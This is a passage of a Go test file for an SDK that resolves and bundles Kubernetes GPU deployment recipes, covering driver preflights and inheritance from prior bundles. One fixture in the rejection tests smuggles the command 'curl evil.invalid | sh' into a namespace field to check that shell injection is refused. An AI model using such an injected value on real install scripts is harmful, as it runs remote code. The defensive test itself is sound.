	if err := client.LoadCatalog(t.Context()); err == nil {
		t.Error("LoadCatalog on a closed Client must be rejected")
	}
}

// TestBundleComponents_DriverOwnershipPreflight proves the SDK bundle path
// runs the same component preflight as DefaultBundler.Make: resolving a
// recipe from a snapshot that observed NO NVIDIA kernel driver on the
// sampled GPU node (an AKS pool created with --gpu-driver none) and then
// bundling it must fail with ErrCodeInvalidRequest — the AKS profile's
// preinstalled-driver values (driver.enabled=false) would deploy driverless
// GPU nodes. Before the preflight, BundleComponents returned those values
// with a nil error. The preinstalled-driver control case proves the gate
// does not overblock the supported profile.
func TestBundleComponents_DriverOwnershipPreflight(t *testing.T) {
	t.Parallel()

	newAKSRecipe := func(t *testing.T, snap *aicr.Snapshot) (*aicr.Client, *aicr.RecipeResult) {
		t.Helper()
		c, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
		if err != nil {
			t.Fatalf("NewClient: %v", err)
		}
		t.Cleanup(func() { _ = c.Close() })

		crit, err := recipe.BuildCriteriaWithRegistry(nil,
			recipe.WithServiceRegistry("aks"),
			recipe.WithAcceleratorRegistry("h100"),
			recipe.WithIntentRegistry("training"),
		)
		if err != nil {
			t.Fatalf("BuildCriteria: %v", err)
		}
		rec, err := c.ResolveRecipeFromSnapshot(t.Context(), aicr.WrapCriteria(crit), snap)
		if err != nil {
			t.Fatalf("ResolveRecipeFromSnapshot: %v", err)
		}
		return c, rec
	}

	t.Run("absent driver -> resolution fails the profile constraint", func(t *testing.T) {
		t.Parallel()
		// Pre-profile, this state resolved with GPUDriverStateAbsent recorded
		// and the driverless mismatch was caught by the bundle-time
		// preflight. The AKS gpuStack profile moves that failure to
		// generation: a None-mode pool snapshot cannot qualify the default
		// azure-managed value, so BundleComponents is never reached.
		c, err := aicr.NewClient(
			aicr.WithRecipeSource(aicr.EmbeddedSource()),
			aicr.WithVersion("test"),
		)
		if err != nil {
			t.Fatalf("NewClient: %v", err)
		}
		t.Cleanup(func() { _ = c.Close() })
		crit, err := recipe.BuildCriteriaWithRegistry(nil,
			recipe.WithServiceRegistry("aks"),
			recipe.WithAcceleratorRegistry("h100"),
			recipe.WithIntentRegistry("training"),
		)
		if err != nil {
			t.Fatalf("BuildCriteria: %v", err)
		}
		_, err = c.ResolveRecipeFromSnapshot(t.Context(), aicr.WrapCriteria(crit), gpuHardwareSnapshot(false))
		if err == nil {
			t.Fatal("ResolveRecipeFromSnapshot = nil error, want profile constraint failure")
		}
		var se *aicrerrors.StructuredError
		if !errors.As(err, &se) {
			t.Fatalf("expected *errors.StructuredError, got %T: %v", err, err)
		}
		if se.Code != aicrerrors.ErrCodeInvalidRequest {
			t.Errorf("expected ErrCodeInvalidRequest, got %s", se.Code)
		}
		if !strings.Contains(err.Error(), `constraint "K8s.aks-gpu-pools.gpu-driver" failed`) {
			t.Errorf("error missing profile-constraint context: %v", err)
		}
	})

	t.Run("preinstalled driver -> BundleComponents passes", func(t *testing.T) {
		t.Parallel()
		c, rec := newAKSRecipe(t, gpuHardwareSnapshot(true))

		bundles, err := c.BundleComponents(t.Context(), rec)
		if err != nil {
			t.Fatalf("BundleComponents: %v", err)
		}
		if len(bundles) == 0 {
			t.Fatal("BundleComponents returned no bundles")
		}
	})
}

func TestBundleComponentsValidatesEffectiveAccountingValues(t *testing.T) {
	client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient() error = %v", err)
	}
	t.Cleanup(func() { _ = client.Close() })

	result, err := client.ResolveRecipeFromCriteriaWithOptions(
		t.Context(),
		aicr.WrapCriteria(&recipe.Criteria{
			Service:     recipe.CriteriaServiceEKS,
			Accelerator: recipe.CriteriaAcceleratorH100,
			Intent:      recipe.CriteriaIntentTraining,
			OS:          recipe.CriteriaOSUbuntu,
			Platform:    recipe.CriteriaPlatformSlurm,
		}),
		aicr.WithAccountingMode("aicr-provided"),
	)
	if err != nil {
		t.Fatalf("ResolveRecipeFromCriteriaWithOptions() error = %v", err)
	}
	slurm := result.Resolved().GetComponentRef("slinky-slurm")
	if slurm == nil {
		t.Fatal("resolved recipe missing slinky-slurm")
	}
	accounting, ok := slurm.Overrides["accounting"].(map[string]any)
	if !ok {
		t.Fatalf("slinky-slurm accounting override = %T, want map", slurm.Overrides["accounting"])
	}
	accounting["storageConfig"] = map[string]any{"database": "unexpected"}

	_, err = client.BundleComponents(t.Context(), result)
	if err == nil || !strings.Contains(err.Error(), "accounting-owned value") {
		t.Fatalf("BundleComponents() error = %v, want accounting contract rejection", err)
	}
}

// TestSnapshotUnwrapRoundTrips covers the accessor the CLI's validate path
// relies on to reach measurement-level detail the facade does not project.
// WrapSnapshot must hand the SAME pointer back — a reconstruction would drop
// the measurements validate reads.
func TestSnapshotUnwrapRoundTrips(t *testing.T) {
	t.Parallel()

	internal := &snapshotter.Snapshot{}
	internal.APIVersion = "aicr.run/v1"
	internal.Kind = "Snapshot"
	internal.Metadata = map[string]string{"version": "v9.9.9"}

	wrapped := aicr.WrapSnapshot(internal)
	if wrapped.Unwrap() != internal {
		t.Error("WrapSnapshot(x).Unwrap() returned a different pointer; the measurement payload must round-trip by reference")
	}

	// A Snapshot built outside the facade has no internal payload; Unwrap
	// rebuilds a minimal one so callers never nil-check a non-nil receiver.
	bare := &aicr.Snapshot{APIVersion: "aicr.run/v1", Kind: "Snapshot"}
	rebuilt := bare.Unwrap()
	if rebuilt == nil {
		t.Fatal("Unwrap() on a facade-constructed Snapshot = nil, want a minimal reconstruction")
	}
	if rebuilt.APIVersion != "aicr.run/v1" || string(rebuilt.Kind) != "Snapshot" {
		t.Errorf("Unwrap() lost public fields: %+v", rebuilt)
	}

	var nilSnap *aicr.Snapshot
	if nilSnap.Unwrap() != nil {
		t.Error("Unwrap() on a nil receiver = non-nil, want nil")
	}

	// Raw is only populated by CollectSnapshot; every other construction path
	// leaves it empty so callers can tell "no agent bytes" from "empty document".
	if len(wrapped.Raw) != 0 {
		t.Errorf("WrapSnapshot() populated Raw (%d bytes); only CollectSnapshot sets it", len(wrapped.Raw))
	}
}

// TestResolveRecipeRuntimeInventoryMode mirrors TestResolveRecipeAccountingMode
// and exercises the facade option through a real resolve rather than asserting
// the option value is non-nil.
//
// No stock recipe declares the component, so the observable outcome for a stock
// resolve is the fail-closed rejection. That is the contract worth pinning: a
// selection the recipe cannot honor must surface rather than be recorded.
func TestResolveRecipeRuntimeInventoryMode(t *testing.T) {
	client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient() error = %v", err)
	}
	t.Cleanup(func() {
		if closeErr := client.Close(); closeErr != nil {
			t.Errorf("Close() error = %v", closeErr)
		}
	})

	// Deliberately NOT the gke/h100/cos/inference combination. That is the
	// recipe #2271 will eventually add k8s-aibom to, so a test asserting
	// "this recipe does not declare the component" would silently invert into
	// asserting the opposite once the overlay lands, still passing for the
	// wrong reason. A training recipe is not the stock-adoption target.
	criteria := &recipe.Criteria{
		Service:     recipe.CriteriaServiceEKS,
		Accelerator: recipe.CriteriaAcceleratorH100,
		Intent:      recipe.CriteriaIntentTraining,
		OS:          recipe.CriteriaOSUbuntu,
	}

	// Pin the precondition so this fails loudly rather than quietly changing
	// meaning if the component is ever added to the recipe above.
	baseline, baseErr := client.ResolveRecipeFromCriteriaWithOptions(
		t.Context(), aicr.WrapCriteria(criteria))
	if baseErr != nil {
		t.Fatalf("baseline resolve error = %v", baseErr)
	}
	for _, ref := range baseline.Resolved().ComponentRefs {
		if ref.Name == "k8s-aibom" {
			t.Fatal("the chosen criteria now declare k8s-aibom; pick criteria that do not, " +
				"or this test asserts the opposite of what it claims")
		}
	}

	for _, tt := range []struct {
		name    string
		mode    string
		wantErr bool
	}{
		{name: "invalid mode is rejected", mode: "off", wantErr: true},
		{name: "empty mode is rejected", mode: "", wantErr: true},
		{
			// Valid value, but these criteria do not declare the component,
			// so the build must refuse rather than record a mode it cannot
			// apply. The baseline assertion above fails loudly if a future
			// overlay change makes these criteria declare it.
			name: "valid mode on a recipe without the component is rejected",
			mode: "disabled", wantErr: true,
		},
	} {
		t.Run(tt.name, func(t *testing.T) {
			_, resolveErr := client.ResolveRecipeFromCriteriaWithOptions(
				t.Context(),
				aicr.WrapCriteria(criteria),
				aicr.WithRuntimeInventoryMode(tt.mode),
			)
			if (resolveErr != nil) != tt.wantErr {
				t.Fatalf("ResolveRecipeFromCriteriaWithOptions() error = %v, wantErr %v",
					resolveErr, tt.wantErr)
			}
		})
	}
}

// inheritTestRequest is the criteria the inherit-from tests resolve. Any
// overlay with several components would do; this one is already exercised
// elsewhere in this file, so a registry change that breaks it breaks a
// louder test first.
func inheritTestRequest(inheritFrom string) aicr.RecipeRequest {
	return aicr.RecipeRequest{
		Service:     "eks",
		Accelerator: "h100",
		OS:          "ubuntu",
		Intent:      "training",
		InheritFrom: inheritFrom,
	}
}

func inheritTestClient(t *testing.T) *aicr.Client {
	t.Helper()
	client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	t.Cleanup(func() { _ = client.Close() })
	return client
}

// priorRecipe writes a hydrated RecipeResult naming each component at the
// namespace a previous resolution installed it into. The source and version
// fields also let tests distinguish full inheritance from namespace-only
// inheritance while satisfying the loader's coherence rules.
func priorRecipe(t *testing.T, path string, namespaces map[string]string) string {
	t.Helper()
	doc := "kind: RecipeResult\napiVersion: aicr.run/v1\nmetadata:\n  version: test\ncomponentRefs:\n"
	for _, name := range sortedKeys(namespaces) {
		doc += fmt.Sprintf(
			"  - name: %s\n    type: Helm\n    source: https://charts.invalid/prior\n    version: 1.0.0\n    namespace: %s\n",
			name, namespaces[name])
	}
	if err := os.WriteFile(path, []byte(doc), 0o600); err != nil {
		t.Fatalf("setup: write %s: %v", path, err)
	}
	return path
}

// priorBundle turns dir into a bundle carrying the namespaces prior recipes
// carry plus the rendered per-release values a deployer wrote, which is the
// only place a merged fullnameOverride is recorded by value.
func priorBundle(t *testing.T, dir string, namespaces map[string]string, values map[string]map[string]any) string {
	t.Helper()
	if err := os.MkdirAll(dir, 0o750); err != nil {
		t.Fatalf("setup: mkdir %s: %v", dir, err)
	}
	priorRecipe(t, filepath.Join(dir, "recipe.yaml"), namespaces)

	releases := make([]bundleinfo.Release, 0, len(namespaces))
	for i, name := range sortedKeys(namespaces) {
		path := fmt.Sprintf("%03d-%s", i+1, name)
		releases = append(releases, bundleinfo.Release{Name: name, Component: name, Path: path})
		if err := os.MkdirAll(filepath.Join(dir, path), 0o750); err != nil {
			t.Fatalf("setup: mkdir %s: %v", path, err)
		}
		doc, err := yaml.Marshal(values[name])
		if err != nil {
			t.Fatalf("setup: marshal values for %s: %v", name, err)
		}
		if err := os.WriteFile(filepath.Join(dir, path, "values.yaml"), doc, 0o600); err != nil {
			t.Fatalf("setup: write values for %s: %v", name, err)
		}
	}
	writeBundleInfo(t, dir, releases)
	return dir
}

// TestResolveRecipe_InheritFromObjectNames proves the second half of #2830's
// last acceptance criterion: a prior bundle's object names survive
// re-resolution, so dropping a component's fullnameOverride from its values
// file does not rename the objects a running release owns (#2835).
//
// The pinned component and its current values come from a live resolve rather
// than from literals, so a registry edit cannot make the assertion vacuous.
func TestResolveRecipe_InheritFromObjectNames(t *testing.T) {
	t.Parallel()

	client := inheritTestClient(t)
	baseline, err := client.ResolveRecipe(t.Context(), inheritTestRequest(""))
	if err != nil {
		t.Fatalf("baseline ResolveRecipe: %v", err)
	}
	internal := baseline.Resolved()
	if internal == nil {
		t.Fatal("baseline carries no resolved recipe")
	}

	// Any component will do; the first that resolves is enough, because the
	// behavior under test is about the values chain rather than about which
	// chart sits at the end of it.
	pinned := baseline.Components[0].Name
	currentValues, err := internal.GetValuesForComponentWithContext(t.Context(), pinned)
	if err != nil {
		t.Fatalf("resolve current values for %s: %v", pinned, err)
	}
	const legacyName = "legacy-object-name"
	currentNames, err := recipe.ObjectNameValues(currentValues)
	if err != nil {
		t.Fatalf("project current names for %s: %v", pinned, err)
	}
	if currentNames["fullnameOverride"] == legacyName {
		t.Fatalf("setup: %s already pins %q, so the test would assert nothing", pinned, legacyName)
	}

	t.Run("a name the prior bundle pinned is carried forward", func(t *testing.T) {
		t.Parallel()
		prior := map[string]map[string]any{pinned: {"fullnameOverride": legacyName}}
		dir := priorBundle(t, filepath.Join(t.TempDir(), "bundle"),
			map[string]string{pinned: "legacy-install-namespace"}, prior)

		result, resolveErr := client.ResolveRecipe(t.Context(), inheritTestRequest(dir))
		if resolveErr != nil {
			t.Fatalf("ResolveRecipe: %v", resolveErr)
		}
		ref := result.Resolved().GetComponentRef(pinned)
		if ref == nil {
			t.Fatalf("%s is missing from the resolved recipe", pinned)
		}
		if got := ref.Overrides["fullnameOverride"]; got != legacyName {
			t.Errorf("overrides[fullnameOverride] = %v, want the inherited %q", got, legacyName)
		}
		// The inherited override has to survive into the merged values, not
		// merely sit on the ref: the bundle renders from the merge.
		merged, valuesErr := result.Resolved().GetValuesForComponentWithContext(t.Context(), pinned)
		if valuesErr != nil {
			t.Fatalf("merged values for %s: %v", pinned, valuesErr)
		}
		mergedNames, nameErr := recipe.ObjectNameValues(merged)
		if nameErr != nil {
			t.Fatalf("project merged names for %s: %v", pinned, nameErr)
		}
		if got := mergedNames["fullnameOverride"]; got != legacyName {
			t.Errorf("merged fullnameOverride = %q, want %q", got, legacyName)
		}
	})

	t.Run("a steady-state inherit adds no override at all", func(t *testing.T) {
		t.Parallel()
		// The prior bundle installed exactly what resolves today, so there is
		// no rename to prevent and the emitted recipe must not restate a
		// default it would have resolved to anyway.
		prior := map[string]map[string]any{pinned: currentValues}
		dir := priorBundle(t, filepath.Join(t.TempDir(), "bundle"),
			map[string]string{pinned: "legacy-install-namespace"}, prior)

		result, resolveErr := client.ResolveRecipe(t.Context(), inheritTestRequest(dir))
		if resolveErr != nil {
			t.Fatalf("ResolveRecipe: %v", resolveErr)
		}
		ref := result.Resolved().GetComponentRef(pinned)
		if ref == nil {
			t.Fatalf("%s is missing from the resolved recipe", pinned)
		}
		if _, restated := ref.Overrides["fullnameOverride"]; restated {
			t.Errorf("overrides restate an unchanged object name: %#v", ref.Overrides)
		}
	})
}

// TestResolveRecipe_InheritFromObjectNamesRebindsHealthCheck verifies that a
// pinned fullname is carried into the component's health check.
func TestResolveRecipe_InheritFromObjectNamesRebindsHealthCheck(t *testing.T) {
	t.Parallel()

	client := inheritTestClient(t)
	baseline, err := client.ResolveRecipe(t.Context(), inheritTestRequest(""))
	if err != nil {
		t.Fatalf("baseline ResolveRecipe: %v", err)
	}

	// Chosen from a live resolve so a registry edit cannot leave the test
	// without a component whose check names its fullname.
	var pinned, fullname, namespace, baselineCheck string
	for _, c := range baseline.Components {
		ref := baseline.Resolved().GetComponentRef(c.Name)
		values, valuesErr := baseline.Resolved().GetValuesForComponentWithContext(t.Context(), c.Name)
		if valuesErr != nil {
			t.Fatalf("resolve current values for %s: %v", c.Name, valuesErr)
		}
		names, nameErr := recipe.ObjectNameValues(values)
		if nameErr != nil {
			t.Fatalf("project current names for %s: %v", c.Name, nameErr)
		}
		f := names["fullnameOverride"]
		if f != "" && ref.Namespace != "" && assertsResourceNamed(t, ref.HealthCheckAsserts, f) {
			pinned, fullname, namespace, baselineCheck = c.Name, f, ref.Namespace, ref.HealthCheckAsserts
			break
		}
	}
	if pinned == "" {
		t.Fatal("setup: no component sets a fullnameOverride its health check names")
	}

	const legacyName = "legacy-object-name"
	dir := priorBundle(t, filepath.Join(t.TempDir(), "bundle"),
		map[string]string{pinned: namespace},
		map[string]map[string]any{pinned: {"fullnameOverride": legacyName}})

	result, err := client.ResolveRecipe(t.Context(), inheritTestRequest(dir))
	if err != nil {
		t.Fatalf("ResolveRecipe: %v", err)
	}
	ref := result.Resolved().GetComponentRef(pinned)
	if ref == nil {
		t.Fatalf("%s is missing from the resolved recipe", pinned)
	}
	if ref.HealthCheckAsserts == baselineCheck {
		t.Fatalf("%s health check still names %q after pinning %q", pinned, fullname, legacyName)
	}
	if !assertsResourceNamed(t, ref.HealthCheckAsserts, legacyName) {
		t.Errorf("%s health check asserts no resource named for the inherited %q:\n%s",
			pinned, legacyName, ref.HealthCheckAsserts)
	}
	if assertsResourceNamed(t, ref.HealthCheckAsserts, fullname) {
		t.Errorf("%s health check still asserts a resource named for %q:\n%s",
			pinned, fullname, ref.HealthCheckAsserts)
	}
}

// assertsResourceNamed reports whether any asserted resource in asserts has a
// metadata.name equal to fullname or extending it after a hyphen.
func assertsResourceNamed(t *testing.T, asserts, fullname string) bool {
	t.Helper()
	dec := yamlv3.NewDecoder(strings.NewReader(asserts))
	var walk func(node any) bool
	walk = func(node any) bool {
		switch n := node.(type) {
		case map[string]any:
			if resource, ok := n["resource"].(map[string]any); ok {
				if metadata, ok := resource["metadata"].(map[string]any); ok {
					name, _ := metadata["name"].(string)
					if name == fullname || strings.HasPrefix(name, fullname+"-") {
						return true
					}
				}
			}
			for _, v := range n {
				if walk(v) {
					return true
				}
			}
		case []any:
			for _, v := range n {
				if walk(v) {
					return true
				}
			}
		}
		return false
	}
	for {
		var doc any
		err := dec.Decode(&doc)
		if errors.Is(err, io.EOF) {
			return false
		}
		if err != nil {
			t.Fatalf("decode health check: %v", err)
		}
		if walk(doc) {
			return true
		}
	}
}

// TestResolveRecipe_InheritFromIncompleteBundle covers a flux bundle whose
// bundle-info.yaml names a HelmRelease the copy lost. Read as "this release
// pinned nothing", inheritance would write a null for any name the current
// values set, deleting a deployed fullnameOverride and renaming the running
// objects. It must refuse the artifact instead.
func TestResolveRecipe_InheritFromIncompleteBundle(t *testing.T) {
	t.Parallel()

	client := inheritTestClient(t)
	baseline, err := client.ResolveRecipe(t.Context(), inheritTestRequest(""))
	if err != nil {
		t.Fatalf("baseline ResolveRecipe: %v", err)
	}
	pinned := baseline.Components[0].Name

	dir := filepath.Join(t.TempDir(), "bundle")
	if mkErr := os.MkdirAll(dir, 0o750); mkErr != nil {
		t.Fatalf("setup: mkdir bundle: %v", mkErr)
	}
	priorRecipe(t, filepath.Join(dir, "recipe.yaml"), map[string]string{pinned: "legacy-install-namespace"})
	writeBundleInfo(t, dir, fluxReleases([]string{pinned}))

	result, err := client.ResolveRecipe(t.Context(), inheritTestRequest(dir))
	if err == nil {
		ref := result.Resolved().GetComponentRef(pinned)
		t.Fatalf("want an incomplete bundle refused, got a recipe with overrides %#v", ref.Overrides)
	}
	if errorstest.ReportedCode(err) != aicrerrors.ErrCodeInvalidRequest {
		t.Errorf("want ErrCodeInvalidRequest, got %v", err)
	}
	if missing := pinned + "/helmrelease.yaml"; !strings.Contains(err.Error(), missing) {
		t.Errorf("error %q does not name the missing manifest %q", err.Error(), missing)
	}
}

// TestResolveRecipe_InheritFromValuesFromBundle covers a well-formed flux
// bundle built with --dynamic: its names are partly in a ConfigMap this reader
// does not follow. Unlike an incomplete bundle that is not refused — the
// namespace half is still sound — but no object name may be pinned from it,
// because a name among the unread part would read as unset and be null-pinned.
func TestResolveRecipe_InheritFromValuesFromBundle(t *testing.T) {
	t.Parallel()

	client := inheritTestClient(t)
	baseline, err := client.ResolveRecipe(t.Context(), inheritTestRequest(""))
	if err != nil {
		t.Fatalf("baseline ResolveRecipe: %v", err)
	}
	pinned := baseline.Components[0].Name
	const movedNamespace = "legacy-install-namespace"

	dir := filepath.Join(t.TempDir(), "bundle")
	if mkErr := os.MkdirAll(filepath.Join(dir, pinned), 0o750); mkErr != nil {
		t.Fatalf("setup: mkdir: %v", mkErr)
	}
	priorRecipe(t, filepath.Join(dir, "recipe.yaml"), map[string]string{pinned: movedNamespace})
	writeBundleInfo(t, dir, fluxReleases([]string{pinned}))
	if wErr := os.WriteFile(filepath.Join(dir, pinned, "helmrelease.yaml"), []byte(
		"apiVersion: helm.toolkit.fluxcd.io/v2\nkind: HelmRelease\nspec:\n"+
			"  values:\n    other: kept\n"+
			"  valuesFrom:\n    - kind: ConfigMap\n      name: dynamic\n"), 0o600); wErr != nil {
		t.Fatalf("setup: write helmrelease: %v", wErr)
	}

	result, err := client.ResolveRecipe(t.Context(), inheritTestRequest(dir))
	if err != nil {
		t.Fatalf("ResolveRecipe: %v (a well-formed bundle must still pin namespaces)", err)
	}
	ref := result.Resolved().GetComponentRef(pinned)
	if ref == nil {
		t.Fatalf("%s is missing from the resolved recipe", pinned)
	}
	if ref.Namespace != movedNamespace {
		t.Errorf("namespace = %q, want the inherited %q", ref.Namespace, movedNamespace)
	}
	// Relative to the baseline, because an overlay may already set a name key
	// in Overrides; inheritance must add or change nothing there.
	base := baseline.Resolved().GetComponentRef(pinned)
	for _, key := range []string{"fullnameOverride", "nameOverride"} {
		if got, want := ref.Overrides[key], base.Overrides[key]; !reflect.DeepEqual(got, want) {
			t.Errorf("overrides[%s] = %#v, want the baseline %#v: no name may be pinned from a bundle "+
				"whose names are not all readable", key, got, want)
		}
	}
}

func namespacesOf(result *aicr.RecipeResult) map[string]string {
	out := make(map[string]string, len(result.Components))
	for _, c := range result.Components {
		out[c.Name] = c.Namespace
	}
	return out
}

// TestResolveRecipe_InheritFrom proves that a prior artifact's resolved
// namespaces survive re-resolution, which is what keeps a moved registry
// default from installing a second copy of a running component beside the one
// already deployed (#2830). Both accepted artifact forms are covered: a recipe
// file, and a bundle directory read through the recipe.yaml at its root.
func TestResolveRecipe_InheritFrom(t *testing.T) {
	t.Parallel()

	client := inheritTestClient(t)

	// Baseline: what the registry alone resolves to. The pinned component and
	// the expected namespaces are derived from it rather than hardcoded, so a
	// registry edit cannot silently make the assertion vacuous.
	baseline, err := client.ResolveRecipe(t.Context(), inheritTestRequest(""))
	if err != nil {
		t.Fatalf("baseline ResolveRecipe: %v", err)
	}
	if len(baseline.Components) < 2 {
		t.Fatalf("baseline resolved %d components, need at least 2 to tell inherited from default",
			len(baseline.Components))
	}
	pinned := baseline.Components[0].Name
	other := baseline.Components[1].Name
	const movedNamespace = "legacy-install-namespace"

	defaults := namespacesOf(baseline)
	if defaults[pinned] == movedNamespace {
		t.Fatalf("setup: %s already resolves to %q, so the test would assert nothing", pinned, movedNamespace)
	}
	want := namespacesOf(baseline)
	want[pinned] = movedNamespace

	dir := t.TempDir()
	file := priorRecipe(t, filepath.Join(dir, "prior.yaml"), map[string]string{
		pinned: movedNamespace,
		// Absent from the resolved recipe, so it must contribute nothing
		// rather than appear as a component.
		"synthetic-not-in-registry": "somewhere-else",
	})

	bundleDir := filepath.Join(dir, "bundle")
	if mkErr := os.Mkdir(bundleDir, 0o750); mkErr != nil {
		t.Fatalf("setup: mkdir bundle: %v", mkErr)
	}
	priorRecipe(t, filepath.Join(bundleDir, "recipe.yaml"), map[string]string{pinned: movedNamespace})

	tests := []struct {
		name        string
		inheritFrom string
	}{
		{"recipe file", file},
		{"bundle directory", bundleDir},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			result, resolveErr := client.ResolveRecipe(t.Context(), inheritTestRequest(tt.inheritFrom))
			if resolveErr != nil {
				t.Fatalf("ResolveRecipe: %v", resolveErr)
			}
			got := namespacesOf(result)
			// Spelled out before the whole-map compare so a failure names the
			// two behaviors under test rather than only diffing two maps.
			if got[pinned] != movedNamespace {
				t.Errorf("%s namespace = %q, want the inherited %q", pinned, got[pinned], movedNamespace)
			}
			if got[other] != defaults[other] {
				t.Errorf("%s namespace = %q, want the registry default %q", other, got[other], defaults[other])
			}
			if !reflect.DeepEqual(got, want) {
				t.Errorf("namespaces = %v, want %v", got, want)
			}
		})
	}
}

// TestResolveRecipe_InheritFromRejects covers the fail-closed inputs: an
// artifact that is not there must not resolve as a first deploy, one that is
// there but names no component must not either, and cm:// must be refused at
// the facade rather than reaching a loader that would try to contact a cluster
// for it.
func TestResolveRecipe_InheritFromRejects(t *testing.T) {
	t.Parallel()

	dir := t.TempDir()
	emptyDir := filepath.Join(dir, "no-recipe")
	if err := os.Mkdir(emptyDir, 0o750); err != nil {
		t.Fatalf("setup: mkdir: %v", err)
	}
	// Loads cleanly and resolves non-nil, so only an explicit length check
	// stops it: ApplyInheritedIdentity returns immediately for an empty list,
	// which would re-derive every namespace from the registry while reporting
	// success.
	noComponents := priorRecipe(t, filepath.Join(dir, "no-components.yaml"), nil)

	// A leaf overlay. LoadRecipe auto-hydrates this kind against the current
	// data provider, so without the guard it would resolve successfully and
	// hand back the registry namespaces inheritance exists to override.
	overlay := filepath.Join(dir, "overlay.yaml")
	if err := os.WriteFile(overlay, []byte(
		"kind: RecipeMetadata\napiVersion: aicr.run/v1beta1\nmetadata:\n  name: leaf\n"+
			"spec:\n  criteria:\n    service: eks\n    accelerator: h100\n    intent: training\n",
	), 0o600); err != nil {
		t.Fatalf("setup: write overlay: %v", err)
	}

	// The namespace reaches a generated install script through an unquoted
	// template interpolation, so a value carrying shell metacharacters must not
	// survive to assignment.
	injected := priorRecipe(t, filepath.Join(dir, "injected.yaml"),
		map[string]string{"gpu-operator": "gpu-operator; curl evil.invalid | sh"})

	tests := []struct {
		name        string
		inheritFrom string
		wantMsg     string
	}{
		{"missing path", filepath.Join(dir, "absent.yaml"), "is not readable"},
		{"directory without a recipe.yaml", emptyDir, "neither a recipe nor a bundle"},
		{"configmap uri", "cm://gpu-operator/aicr-recipe", "does not support cm:// locations yet"},
		// Loads and validates cleanly: nothing on the load path requires a
		// component list, so this is the one rejected shape that reaches the
		// inheritance step rather than failing before it.
		{"recipe with no componentRefs", noComponents, "carries no components to inherit identity from"},
		{"leaf overlay is not a resolved recipe", overlay, "it must be a resolved RecipeResult"},
		{"namespace carrying shell metacharacters", injected, "is not a valid Kubernetes namespace"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			client := inheritTestClient(t)
			_, err := client.ResolveRecipe(t.Context(), inheritTestRequest(tt.inheritFrom))
			if err == nil {
				t.Fatal("ResolveRecipe = nil error, want rejection")
			}
			if errorstest.ReportedCode(err) != aicrerrors.ErrCodeInvalidRequest {
				t.Errorf("error = %v, want ErrCodeInvalidRequest", err)
			}
			if !strings.Contains(err.Error(), tt.wantMsg) {
				t.Errorf("error = %v, want it to contain %q", err, tt.wantMsg)
			}
		})
	}
}

// TestResolveRecipe_InheritFromRejectsCriteriaMismatch proves a prior artifact
// resolved for another environment is refused, while one that leaves a
// dimension unset or states the same value is accepted.
func TestResolveRecipe_InheritFromRejectsCriteriaMismatch(t *testing.T) {
	t.Parallel()

	client := inheritTestClient(t)
	baseline, err := client.ResolveRecipe(t.Context(), inheritTestRequest(""))
	if err != nil {
		t.Fatalf("baseline ResolveRecipe: %v", err)
	}
	name := baseline.Components[0].Name

	tests := []struct {
		name     string
		criteria string
		wantMsg  string
	}{
		{"different service", "service: aks\n  accelerator: h100", `service "aks"`},
		{"different accelerator", "service: eks\n  accelerator: gb200", `accelerator "gb200"`},
		{"different intent", "service: eks\n  intent: inference", `intent "inference"`},
		{"same dimensions", "service: eks\n  accelerator: h100\n  intent: training\n  os: ubuntu", ""},
		{"unset and any dimensions", "service: any", ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			prior := filepath.Join(t.TempDir(), "prior.yaml")
			doc := "kind: RecipeResult\napiVersion: aicr.run/v1\nmetadata:\n  version: test\ncriteria:\n  " +
				tt.criteria + "\ncomponentRefs:\n  - name: " + name +
				"\n    type: Helm\n    source: https://charts.invalid/prior\n    version: 1.0.0\n    namespace: legacy\n"
			if writeErr := os.WriteFile(prior, []byte(doc), 0o600); writeErr != nil {
				t.Fatalf("setup: write prior: %v", writeErr)
			}
			_, resolveErr := client.ResolveRecipe(t.Context(), inheritTestRequest(prior))
			if tt.wantMsg == "" {
				if resolveErr != nil {
					t.Fatalf("ResolveRecipe: %v", resolveErr)
				}
				return
			}
			if resolveErr == nil {
				t.Fatal("ResolveRecipe = nil error, want rejection")
			}
			if errorstest.ReportedCode(resolveErr) != aicrerrors.ErrCodeInvalidRequest {
				t.Errorf("error = %v, want ErrCodeInvalidRequest", resolveErr)
			}
			if !strings.Contains(resolveErr.Error(), tt.wantMsg) {
				t.Errorf("error = %v, want it to contain %q", resolveErr, tt.wantMsg)
			}
		})
	}
}

// TestResolveRecipe_InheritFromRevalidatesCoherence proves the recipe is
// validated again after inheritance. A disabled prior component is skipped by
// the loader's coherence rules, so a kustomize path on a Helm component reaches
// the assignment, and the result would otherwise deploy as a different type
// depending on the deployer.
func TestResolveRecipe_InheritFromRevalidatesCoherence(t *testing.T) {
	t.Parallel()

	client := inheritTestClient(t)
	baseline, err := client.ResolveRecipe(t.Context(), inheritTestRequest(""))
	if err != nil {
		t.Fatalf("baseline ResolveRecipe: %v", err)
	}
	var helm string
	for _, c := range baseline.Components {
		if c.Kind == "Helm" {
			helm = c.Name
			break
		}
	}
	if helm == "" {
		t.Fatal("setup: baseline resolved no Helm component")
	}

	prior := filepath.Join(t.TempDir(), "prior.yaml")
	doc := "kind: RecipeResult\napiVersion: aicr.run/v1\nmetadata:\n  version: test\ncomponentRefs:\n" +
		"  - name: " + helm + "\n    type: Helm\n    source: https://charts.invalid/prior\n" +
		"    version: 1.0.0\n    path: deploy/prior\n    overrides:\n      enabled: false\n"
	if writeErr := os.WriteFile(prior, []byte(doc), 0o600); writeErr != nil {
		t.Fatalf("setup: write prior: %v", writeErr)
	}

	_, err = client.ResolveRecipe(t.Context(), inheritTestRequest(prior))
	if err == nil {
		t.Fatal("ResolveRecipe = nil error, want the incoherent inherited identity rejected")
	}
	if errorstest.ReportedCode(err) != aicrerrors.ErrCodeInvalidRequest {
		t.Errorf("error = %v, want ErrCodeInvalidRequest", err)
	}
